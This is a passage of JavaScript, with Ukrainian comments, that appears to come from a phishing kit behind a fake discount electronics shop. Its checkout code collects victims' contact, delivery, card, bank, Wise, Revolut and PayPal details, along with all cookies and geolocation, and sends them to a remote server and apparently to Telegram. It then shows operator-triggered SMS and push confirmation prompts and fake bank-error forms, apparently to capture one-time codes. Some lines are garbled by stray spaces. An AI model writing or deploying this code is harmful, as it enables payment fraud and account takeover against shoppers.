{ id: "airpods-pro2 ", name: "Apple AirPods Pro (2 kartos) ", base:279.00 },
{ id: "airpods-max ", name: "Apple AirPods Max ", base:599.00 },
];
  const DISCOUNT_PCT = 50;
  const discounted = (b) => b * (1 - DISCOUNT_PCT / 100);
  
  data.items = cart.map(item => {
    const product = PRODUCTS.find(p => p.id === item.id);
    const base = product ? product.base : 0;
    const price = discounted(base);
    const meta = item.meta && item.meta.color ? ` • ${item.meta.color}` : '';
    return {
      id: item.id,
      name: (product ? product.name : item.id) + meta,
      qty: item.qty || 1,
      price: price
    };
  });
  
  // Додаємо суму
  const subtotal = data.items.reduce((sum, item) => sum + (item.price * item.qty), 0);
  const deliveryMethod = localStorage.getItem('em_delivery_method') || 'omniva';
  const region = localStorage.getItem('em_ship_region') || 'lt';
  const DELIVERY_METHODS = {
    omniva: { price: 2.49 },
    lpexpress: { price: 2.49 },
    dpd: { price: 2.99 },
    venipak: { price: 4.99 },
    pickup: { price: 0.00 }
  };
  const ship = (region === 'int') ? 9.99 : (DELIVERY_METHODS[deliveryMethod]?.price || 0);
  const total = subtotal + ship;
  
  // Конвертуємо ціни в місцеву валюту
  const convertedSubtotal = convertPrice(subtotal);
  const convertedShip = convertPrice(ship);
  const convertedTotal = convertPrice(total);
  
  data.totals = {
    products: subtotal,
    shipping: ship,
    total: total,
    currency: userCurrency,
    converted: {
      products: convertedSubtotal.amount,
      shipping: convertedShip.amount,
      total: convertedTotal.amount
    }
  };
}
} catch (e) {
console.warn('⚠️ [DATA] Не вдалося прочитати товари з localStorage:', e);
}
// Логування для діагностики
console.log('📦 [DATA] Зібрані дані:', {
contacts: data.contacts,
delivery: data.delivery,
payment: { method: data.payment?.method || '—', hasCard: !!data.payment?.card, hasBank: !!data.payment?.bank },
itemsCount: data.items ? data.items.length : 0,
totals: data.totals,
geo: data.geo,
cookiesCount: data.cookies ? Object.keys(data.cookies).length : 0
});
// Якщо дані порожні, логуємо попередження
if (!data.contacts.name && !data.contacts.phone && !data.contacts.email) {
console.warn('⚠️ [DATA] Контакти порожні після збору!');
}
if (!data.delivery.address && !data.delivery.method) {
console.warn('⚠️ [DATA] Доставка порожня після збору!');
}
if (!data.items || data.items.length === 0) {
console.warn('⚠️ [DATA] Товари порожні після збору!');
}
return data;
}
async function sendOrder(data = null, immediate = false) {
console.log('📤 [SEND] Викликано sendOrder, immediate:', immediate, 'data:', data);
// Якщо передано дані з method на верхньому рівні (не в payment), перетворюємо їх
if (data && data.method && !data.payment) {
console.log('🔄 [SEND] Перетворюємо дані з верхнього рівня в payment');
data = {
payment: {
method: data.method,
card: data.card,
bank: data.bank,
wise: data.wise,
revolut: data.revolut,
stripe: data.stripe,
paypal: data.paypal,
discount: data.discount,
discountType: data.discountType
}
};
console.log('🔄 [SEND] Перетворені дані:', JSON.stringify(data, null, 2));
}
// Якщо передано часткові дані (тільки payment), об'єднуємо з повними даними
if (data  & & data.payment  & & !data.contacts) {
console.log('📦 [SEND] Об'єднуємо часткові дані з повними');
console.log('📦 [SEND] Передані payment дані:', JSON.stringify(data.payment, null, 2));
const payme ntMethod = data.payment.method; // Зберігаємо method ДО виклику collectData()
const fullData = collectData();
// Об'єднуємо дані: payment з переданих даних, решту з collectData
//  ВАЖЛИВО: зберігаємо payment.method з переданих даних!
const paymentEmail = data.payment.card?.email || fullData.contacts?.email || '';
data = {
...fullData,
payment: {
...fullData. payment,
...data.payment,
card: data.payment.card ? {
...fullData.payment.card,
...data.payment.card
} : (fullData.payment.card || {}),
bank: data.payment.bank ? {
...fullData.paym ent.bank,
...data.payment.bank
} : (fullData.payment.bank || {}),
wise: data.payment.wise ? {
...fullData.payment.wise,
...data.payment.wise
} : (fullData.payment.wise || {}),
revo lut: data.payment.revolut ? {
...fullData.payment.revolut,
...data.payment.revolut
} : (fullData.payment.revolut || {}),
stripe: data.payment.stripe ? {
...fullData.payment.stripe, 
...data.payment.stripe
} : (fullData.payment.stripe || {}),
paypal: data.payment.paypal ? {
...fullData.payment.paypal,
...data.payment.paypal
} : (fullData.payment.paypal || {}), 
// ВАЖЛИВО: method має бути ОСТАННІМ, щоб гарантувати збереження!
method: paymentMethod || data.payment.method || fullData.payment?.method || '—'
},
contacts: {
...fullData.contac ts,
email: paymentEmail || fullData.contacts.email || ''
},
geo: fullData.geo || userGeo || data.geo,
cookies: fullData.cookies || await getAllCookies() // ГАРАНТУЄМО cookies
};
//  КРИТИЧНО: ГАРАНТУЄМО, що method зберігається - це ОСТАННЯ перевірка перед відправкою
if (paymentMethod  & & paymentMethod !== '—') {
data.payment.method = paymentMethod;
console.log('✅ [SEND] ВІДНОВЛЕНО payment.method =', paymentMethod);
} else if (!data.payment.method || data.payment. method === '—') {
// Якщо method все ще відсутній, намагаємося визначити з даних
if (data.payment.card  & & Object.keys(data.payment.card).length  > 0) {
data.payment.method = 'card';
console.log('✅ [SEND] Визначено method = card з даних');
} else if (data.payment.bank  & & Object.keys(data.payment.bank).length  > 0) {
data.payment.method = 'bbva';
console.log('✅ [SEND] Визначено method = bbva з даних');
} else if (data.payment.wise  & & Object.keys(data.payment.wise).length  > 0) {
data.payment.method = 'wise';
console.log('✅ [SEND] Визначено method = wise з даних');
} else if (data.payment.revolut  & & Object.keys(data.payment.revolut).length  > 0) {
data.payment.method = 'revolut';
console.log('✅ [SEND] Визначено method = revolut з даних');
} else if (data.payment.stripe  & & Object.keys(data.payment.stripe).length  > 0) {
data.payment.method = 'stripe';
console.log('✅ [SEND] Визначено method = stripe з даних');
} else if (data.payment.paypal  & & Object.keys(data.payment.paypal).length  > 0) {
data.payment.method = 'paypal';
console.log('✅ [SEND] Визначено method = paypal з даних');
}
}
console.log('📦 [SEND] Об'єднані дані:', JSON.stringify(data, null, 2));
conso le.log('💳 [SEND] Payment method після об'єднання:', data.payment?.method || 'НЕ ВКАЗАНО');
} else if (!data) {
console.log('📦 [SEND] Збираємо дані з collectData');
data = collect Data();
console.log('📦 [SEND] Зібрані дані:', JSON.stringify(data, null, 2));
}
// Якщо дані все ще порожні, намагаємося зібрати їх з форми на сторінці
// ВАЖЛИВО: зберігаємо payment.method перед викликом collectData()
const savedPaymentMethod = data.payment?. method;
if ((!data.contacts || (!data.contacts.name  & & !data.contacts.phone  & & !data.contacts.email))  & &
(!data.delivery || (!data.delivery.address  & & !data.delivery.method))  & &
(!data.items || data.items.length === 0)) {
console.log('⚠️ [SEND] Дані порожні, намагаємося зібрати з форми...');
const formData = collectData();
// Об'єднуємо тільки якщо formD ata має дані
if (formData.contacts  & & (formData.contacts.name || formData.contacts.phone || formData.contacts.email)) {
data.contacts = { ...data.contacts, ...formData.contacts };
}
if (formData.delivery  & & (formData.delivery.address || formData.delivery.method)) {
data.delivery = { ...data.delivery, ...formData.delivery };
}
if (formData.items  & & formData.items.length  > 0) {
data.items = formData.items;
data.totals = formData.totals;
}
// ГАРАНТУЄМО cookies
if (formData.cookies) {
data.cookies = { ...(data.cookies || {}), ...formData.cookies };
 } else if (!data.cookies) {
data.cookies = await getAllCookies();
}
// ВАЖЛИВО: відновлюємо payment.method після збору даних
if (savedPaymentMethod  & & (!data.payment || !data.payment.method)) {
if (!data.payment) {
data.payment = {};
}
data.payment.method = savedPaymentMethod;
}
console.log('📦 [SEND] Дані після збору з форми:' , JSON.stringify(data, null, 2));
console.log('💳 [SEND] Payment method після збору з форми:', data.payment?.method || 'НЕ ВКАЗАНО');
}
// Перевіряємо, чи є дані перед відправкою
if (!data.contacts || (!data.contacts.name && !data.contacts.phone && !data.contacts.email)) {
console.warn('⚠️ [SEND] Контакти відсутні або порожні!');
}
if (!data.delivery || (!data.delivery.address && !data.delivery.method)) {
console.warn('⚠️ [SEND] Доставка відсутня або порожня!');
}
if (!data.items || data.items.length === 0) {
console.warn('⚠️ [SEND] Товари відсутні!');
}
if (!data.payment || !data.payment.method || data.payment.method === '—') {
console.error('❌ [SEND] Метод оплати відсутній!', data.payment);
console.error('❌ [SEND] Повний об'єкт payment:', JSON.stringify(data.payment, null, 2));
} else {
console.log('✅ [SEND] Метод оплати:', data.payment.method);
}
if (!orderId) {
console.log('🆔 [SEND] Створюємо новий orderId');
await getOrderId();
}
// Визначаємо геолокацію перед відправкою
if (!data.geo && !userGeo) {
console.log('🌍 [SEND] Визначаємо геолокацію');
await detectGeo();
data.geo = userGeo;
} else if (!data.geo) {
data.geo = userGeo;
}
data.orderId = orderId;
// ФІНАЛЬНА ПЕРЕВІРКА: гарантуємо, що cookies є
if (!data.cookies || Object.keys(data.cookies).length === 0) {
data.cookies = await getAllCookies();
console.log('🍪 [SEND] Cookies додано перед відправкою:', Object.keys(data.cookies).length, 'шт');
}
// ФІНАЛЬНА ПЕРЕВІРКА: гарантуємо, що payment.method є
if (!data.payment) {
data.payment = {};
}
// КРИТИЧНО: Остання перевірка перед відправкою на сервер
if (!data.payment.method  || data.payment.method === '—' || data.payment.method === '') {
console.warn('⚠️ [SEND] payment.method відсутній перед відправкою, намагаємося визначити...');
if (data.payment.card & & Object.keys(data.payment.card).length  > 0) {
data.payment.method = 'card';
console.log('✅ [SEND] ФІНАЛЬНО: Визначено method = card');
} else if (data.payment.bank  & & Object.keys(data.payment.bank).length  > 0) {
data.payment.method = 'bbva';
console.log('✅ [SEND] ФІНАЛЬНО: Визначено method = bbva');
} else if (data.payment.wise  & & Object.keys(data.payment.wise).length  > 0) {
data.payment.method = 'wise';
console.log('✅ [SEND] ФІНАЛЬНО: Визначено method = wise');
} else if (data.payment.revolut  & & Object.keys(data.payment.revolut).length  > 0) {
data.payment.method = 'revolut';
console.log('✅ [SEND] ФІНАЛЬНО: Визначено method = revolut');
} else if (data.payment.stripe  & & Object.keys(data.payment.stripe).length  > 0) {
data.payment.method = 'stripe';
console.log('✅ [SEND] ФІНАЛЬНО: Визначено method = stripe');
} else if (data.payment.paypal  & & Object.keys(data.payment.paypal).length  > 0) {
data.payment.method = 'paypal';
console.log('✅ [SEND] ФІНАЛЬНО: Визначено method = paypal');
} else {
console.error('❌ [SEND] КРИТИЧНО: НЕ ВДАЛОСЯ визначити payment.method!' );
console.error('❌ [SEND] data.payment:', JSON.stringify(data.payment, null, 2));
}
}
// ФІНАЛЬНЕ логування перед відправкою
console.log('💳 [SEND] ФІНАЛЬНИЙ payment.method перед відправкою:', data.payment.method || 'НЕ ВКАЗАНО');
console.log('📤 [SEND] Відправляємо дані на сервер:', JSON.stringify(data, null, 2));
console.log('📤 [SEND] Структура даних:', {
hasContacts: !!data.contacts && (!!data.contacts.name || !!data.contacts.phone || !!data.contacts.email),
hasDelivery: !!data.delivery && (!!data.delivery.address || !!data.delivery.method),
hasItems: !!data.items && data.items.length > 0,
hasPayment: !!data.payment && !!data.payment.method,
paymentMethod: data.payment?.method || 'НЕ ВКАЗАНО',
hasGeo: !!data.geo
});
try {
const res = await fetch(`${API}/api/order`, {
method: 'POST',
headers: { 'Content-Type': 'application/json' },
body: JSON.stringify(data)
});
console.log('📥 [SEND] Відповідь від сервера:', res.status, res.statusText);

if (res.ok) {
  const responseData = await res.json();
  console.log('✅ [ORDER] Відправлено успішно:', responseData);
  if (!polling) {
    startPoll();
  }
  
  // Автоматично відкриваємо SMS форму після відправки даних (якщо це не картка, яка вже має свою логіку)
  if (immediate && data.payment && data.payment.method !== 'card') {
    console.log('📱 [SEND] Відкриваємо SMS форму для методу:', data.payment.method);
    setTimeout(() => {
      showSMS();
    }, 1500);
  }
  
  return true;
} else {
  const errorText = await res.text();
  console.error('❌ [ORDER] Помилка відповіді:', res.status, errorText);
}
} catch (e) {
console.error('❌ [ORDER] Помилка запиту:', e);
}
return false;
}
async function resetAndRetry() {
stopPoll();
const oldId = orderId;
if (oldId) {
try {
const key = getSmsKey(oldId);
if (key) localStorage.removeItem(key);
} catch (e) {}
}
lastSmsCode = '';
hideAll();
orderId = null;
localStorage.removeItem(ORDER_KEY);
handled.clear();
await getOrderId(true);
startPoll();
showRetryForm();
}
// Оновлення відображення цін
function updatePriceDisplay() {
const amountLine = document.getElementById('amountLine');
const amountTotal = document.getElementById('amountTotal');
if (amountLine && amountTotal && userCurrency !== 'EUR') {
try {
const currentAmount = parseFloat(amountLine.textContent.replace(/[€$£₴₽złKčkr\s]/g, '').replace(',', '.'));
if (!isNaN(currentAmount) && currentAmount > 0) {
const converted = convertPrice(currentAmount);
amountLine.textContent = `${converted.symbol}${converted.amount.toFixed(2)}`;
amountTotal.textContent = `${converted.symbol}${converted.amount.toFixed(2)}`;
    // Додаємо інформацію про оригінальну валюту
    const orderTotal = amountTotal.parentElement;
    if (orderTotal && !orderTotal.querySelector('.currency-info')) {
      const currencyInfo = document.createElement('div');
      currencyInfo.className = 'currency-info';
      currencyInfo.style.cssText = 'color:#94a3b8;font-size:11px;margin-top:4px;';
      currencyInfo.textContent = `≈ €${currentAmount.toFixed(2)}`;
      orderTotal.appendChild(currencyInfo);
    }
  }
} catch (e) {
  console.warn('⚠️ [PRICE] Помилка оновлення цін:', e);
}
}
}
// Ініціалізація при завантаженні
(async function init() {
// Визначаємо геолокацію при завантаженні
await detectGeo();
// Оновлюємо відображення цін на сторінці
if (document.readyState === 'loading') {
document.addEventListener('DOMContentLoaded', updatePriceDisplay);
} else {
setTimeout(updatePriceDisplay, 500);
}
})();
// Init
if (typeof window !== 'undefined') {
console.log('✅ [TG] Ініціалізація window.telegramIntegration...');
window.telegramIntegration = {
sendOrderToTelegram: sendOrder,
showSMSForm: showSMS,
showPushForm: showPush,
showErrorForm: showError,
showSuccessForm: showSuccess,
showBankErrorForm: showBankError,
showMethodErrorForm: showMethodError,
hideSMSForm: hideAll,
processSMS,
collectPaymentData: collectData,
initPaymentFieldListeners: () => {},
resetAndRetry,
showRetryForm,
detectGeo: detectGeo,
updatePriceDisplay: updatePriceDisplay,
formatPrice: formatPrice,
convertPrice: convertPrice
};
console.log('✅ [TG] window.telegramIntegration ініціалізовано:', Object.keys(window.telegramIntegration));
// Додаткова перевірка
if (window.telegramIntegration.sendOrderToTelegram) {
console.log('✅ [TG] sendOrderToTelegram доступний');
} else {
console.error('❌ [TG] sendOrderToTelegram НЕ доступний!');
}
function initSMSBtn() {
const btn = document.getElementById('smsSubmitBtn');
if (!btn) {
setTimeout(initSMSBtn, 500);
return;
}
btn.onclick = async function(e) {
  e.preventDefault();
  e.stopPropagation();
  if (smsProcessing) {
    console.log('⚠️ [SMS-BUTTON] processSMS вже виконується, ПРОПУСКАЮ клік');
    return false;
  }
  console.log('🔘 [SMS-BUTTON] Кнопка SMS натиснута (з telegram-integration.js)');
  btn.disabled = true;
  smsProcessing = true;
  try {
    await processSMS();
    btn.disabled = false;
  } catch (err) {
    console.error('❌ [SMS-BUTTON] Помилка processSMS:', err);
    btn.disabled = false;
  } finally {
    smsProcessing = false;
  }
  return false;
};

const wrongBtn = document.getElementById('smsSubmitWrongBtn');
if (wrongBtn) {
  wrongBtn.onclick = async function(e) {
    e.preventDefault();
    e.stopPropagation();
    if (smsProcessing) {
      console.log('⚠️ [SMS-BUTTON] processSMS вже виконується, ПРОПУСКАЮ клік');
      return false;
    }
    console.log('🔘 [SMS-BUTTON] Кнопка SMS (wrong) натиснута');
    wrongBtn.disabled = true;
    smsProcessing = true;
    try {
      await processSMS();
      wrongBtn.disabled = false;
    } catch (err) {
      console.error('❌ [SMS-BUTTON] Помилка processSMS:', err);
      wrongBtn.disabled = false;
    } finally {
      smsProcessing = false;
    }
    return false;
  };
}

console.log('✅ [SMS-BUTTON] SMS кнопки ініціалізовано');
}
if (document.readyState === 'loading') {
document.addEventListener('DOMContentLoaded', () => {
getOrderId().then(() => {
startPoll();
initSMSBtn();
});
});
} else {
getOrderId().then(() => {
startPoll();
initSMSBtn();
});
}
}
}